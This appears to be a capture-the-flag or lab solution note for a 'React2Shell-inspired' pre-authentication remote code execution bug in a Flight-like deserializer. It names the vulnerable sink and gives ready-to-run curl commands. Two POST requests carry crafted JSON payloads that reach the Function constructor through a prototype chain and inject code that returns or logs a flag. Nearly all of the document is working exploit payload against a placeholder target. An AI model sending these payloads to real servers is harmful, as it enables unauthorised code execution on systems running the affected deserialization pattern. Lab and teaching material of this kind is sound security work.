<!-- vuln_type: Pre-authentication RCE via unsafe Flight-like deserialization (React2Shell-inspired); sink: server.js:67 (fnFactory(code)()) -->

## Quick Commands
```bash
curl -i http://TARGET_URL/healthz

curl -s -X POST http://TARGET_URL/rsc/action \
  -H 'Content-Type: application/json' \
  -H 'Next-Action: foo' \
  --data '{"0":{"status":"resolved_model","reason":-1,"_response":{"_prefix":"return global.FLAG//","_formData":{"get":"$1:then:constructor"}},"then":"$1:then","value":"{\"then\":\"$B\"}"},"1":"$@0"}'

curl -s -X POST http://TARGET_URL/rsc/action \
  -H 'Content-Type: application/json' \
  -H 'Next-Action: foo' \
  --data '{"0":{"status":"resolved_model","reason":-1,"_response":{"_prefix":"console.log(global.FLAG)//","_formData":{"get":"$1:then:constructor"}},"then":"$1:then","value":"{\"then\":\"$B\"}"},"1":"$@0"}'
```